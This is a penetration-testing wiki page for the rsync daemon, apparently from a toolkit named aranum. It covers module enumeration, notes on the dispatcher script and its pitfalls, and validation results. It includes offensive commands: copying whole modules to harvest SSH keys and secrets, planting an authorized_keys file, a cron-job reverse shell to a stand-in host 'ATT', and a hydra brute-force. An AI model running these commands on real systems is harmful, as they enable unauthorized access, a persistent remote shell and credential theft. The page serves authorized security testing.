---
service: rsync
title: Rsync
ports: 873
aliases: rsyncd
---

# Rsync — quick wins

**When you see it:** 873/tcp open and `rsync rsync://H/` returns a module list — the dispatcher
flags this as `UNAUTH rsync unauthenticated modules`, but a published module list only proves
the daemon is **willing to list its modules anonymously**. The modules themselves may still
require `auth users` / `secrets file` before a transfer succeeds. Confirm anonymous read access
by actually listing a module's contents (`rsync rsync://H/MODULE/`) before scoring the service
as compromised. A `@ERROR: auth failed on module MODULE` on the listing step is auth, not
access.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to the target — clean
> up any pushed files after the engagement.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-rsync.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-rsync.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `873`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `ssh`

### Phase catalog

- **1 / discovery** — rsync daemon reachability
- **2 / enumeration** — Module listing checks

### Risk & scope

- Tags: `file-share`, `backup`.
- Priority base: `650`.
- Next action: Review anonymous modules and high-value paths

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
nmap -sV --script rsync-list-modules -p 873 H   # version + module names via NSE
rsync rsync://H/                                  # list modules (short form)
rsync rsync://H/MODULE                            # list contents of MODULE
nc -nv H 873                                      # banner grab; send "@RSYNCD: 31.0" then "#list"
```

## Quick wins

### Confirm anonymous access to a module (do this before claiming compromise)
```sh
rsync rsync://H/MODULE/            # list the module's top-level contents
# success → module is anonymously readable; the dispatcher UNAUTH hit is real.
# @ERROR: auth failed on module MODULE → the module requires creds; the hit is a
#         fingerprint only.
# @ERROR: chroot ... / @ERROR: access denied → path/permission issue on the server;
#         still requires creds elsewhere.
```
The dispatcher only lists modules and saves each listing to `${MODULE}_listing_<port>.txt`;
it does **not** read those files or classify the per-module ACL. Open each listing (or
re-run by hand) before escalating.

### Enumerate and pull a confirmed-anonymous module
```sh
rsync -av rsync://H/MODULE ./loot/
```
*Why:* if the module has no `auth users` or `secrets file` set in `rsyncd.conf`, rsync
transfers all files without prompting — harvest configs, SSH keys, and application secrets
directly.

### Config-file leak — find rsyncd.conf via a readable module
```sh
rsync -av rsync://H/MODULE/ . --include="*.conf" --include="*.secret*" --exclude="*"
# look for: path =, secrets file =, auth users =
```
*Why:* pulling `rsyncd.conf` (often at `/etc/rsyncd.conf`) reveals `secrets file` paths
and the disk path each module maps to — use those to pivot to targeted reads.

### Push files to a writable module ✏️
```sh
# plant an authorized_keys (if module maps to a home dir)
rsync -av ~/.ssh/id_rsa.pub rsync://H/MODULE/.ssh/authorized_keys

# or push a cron job (if module maps to /var/spool/cron)
echo "* * * * * bash -i >& /dev/tcp/ATT/4444 0>&1" > /tmp/rcron
rsync -av /tmp/rcron rsync://H/MODULE/root
```
*Why:* writable unauthenticated modules allow arbitrary file placement; the write path
depends on what filesystem path the module exposes (`path =` in rsyncd.conf).

### Brute-force a password-protected module
```sh
hydra -l admin -P /usr/share/wordlists/rockyou.txt rsync://H/MODULE
```
*Why:* some modules set `auth users` with weak credentials; hydra speaks the rsync protocol
natively.

## aranum helpers
- `aranumtoolkit/network/enum-rsync.sh` — dispatcher. Two phases per target:
  - **Module list** — `rsync --port=<port> rsync://<host>/` with `timeout 10`. Separates
    stdout (module lines) from stderr (`@RSYNCD:`/`@ERROR:` banners) and requires a tab
    character in the line to accept a module name (rejects MOTD text like
    `Authorized users only` that older parsers promoted to a fake `Authorized` module).
    Parses modules regardless of rsync exit code — some daemons close with rc=5/10/23
    after advertising the list, and the earlier `rc=0 only` gate dropped those silently.
  - **Per-module listing** — walks the first **10** modules at most (`[ "$listed" -ge 10 ] && break`),
    runs `rsync --port=<port> rsync://<host>/<mod>/` with `timeout 10`, saves the output
    to `${mod}_listing_${port}.txt`, and does **not** inspect it. There is no auth check:
    a module whose listing contains `@ERROR: auth failed` is still counted and the host
    still flagged `UNAUTH`.
  - **HIGH-VALUE flag** — fires on module **name** match against
    `^(etc|home|root|backup|var|srv|www)$`. This is a name-only heuristic; a module
    literally called `home` that chroots to an empty directory, and one called `public`
    that maps `/root`, are both misclassified.
  - Timeouts (`timeout 10`) are hard-coded in both phases; the `--timeout` flag parsed by
    the common arg parser has no effect on either probe. IPv6 addresses are bracketed
    before being placed in the URL so `::1` isn't parsed as a remote-shell syntax.
  - External tools the dispatcher actually calls: `rsync` and `timeout`. The capability
    block below lists `host` — that is a sync bug in the auto-generated block, not a
    real dependency.

## Gotchas
- `@ERROR: access denied to MODULE from ...` — your source IP is blocked by `hosts allow`
  in `rsyncd.conf`, not necessarily an auth failure; try from a different host.
- Module list may be empty even on a live service if `list = false` is set for all modules;
  try guessing common names (`backup`, `data`, `home`, `www`).
- 11th+ modules are never probed — the dispatcher stops at `listed=10`. Rerun by hand
  (or raise the cap in the script) when the module list exceeds ten; a target with 15
  modules has five unlisted after the dispatcher finishes.
- `UNAUTH rsync unauthenticated modules` means "the daemon listed its modules
  anonymously", not "the modules themselves accept anonymous transfers". Always open
  `${MODULE}_listing_${port}.txt` (or re-list by hand) before escalating — modules with
  `auth users` set are counted the same as fully open ones.
- HIGH-VALUE is a name-only heuristic. A path on disk named `/etc` would raise the
  flag; a `public` module backed by `/root/` would not. Read the listing, not the name.
- `--checksum` mode: rsync by default skips files with matching size+mtime; use `-c` if
  you suspect truncated transfers.
- Pushing files requires the daemon to run as a user with write permission on the path; many
  read-only module configs omit `read only = false` explicitly, which means read-only is the
  default.

## Sources
- HackTricks `873-pentesting-rsync`; Hackviser Rsync pentesting;
  ivanversluis/pentest-hacktricks `873-pentesting-rsync.md`; VeryLazyTech Rsync port 873.

A successful module read with `ENUM_USER` / `ENUM_PASSWORD` set is emitted as an auth success line — successful auth against an rsyncd module with working credentials is a direct file-read primitive.

<!-- rev10:capabilities:start -->
<!-- synced from enum-rsync.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--output`
- `--port`
- `--targets`
- `--timeout`

### External tools used

`host`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-rsync.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `vimagick/rsyncd`

**Wire-protocol surface:** vimagick/rsyncd serves rsync daemon on 873/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.16s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

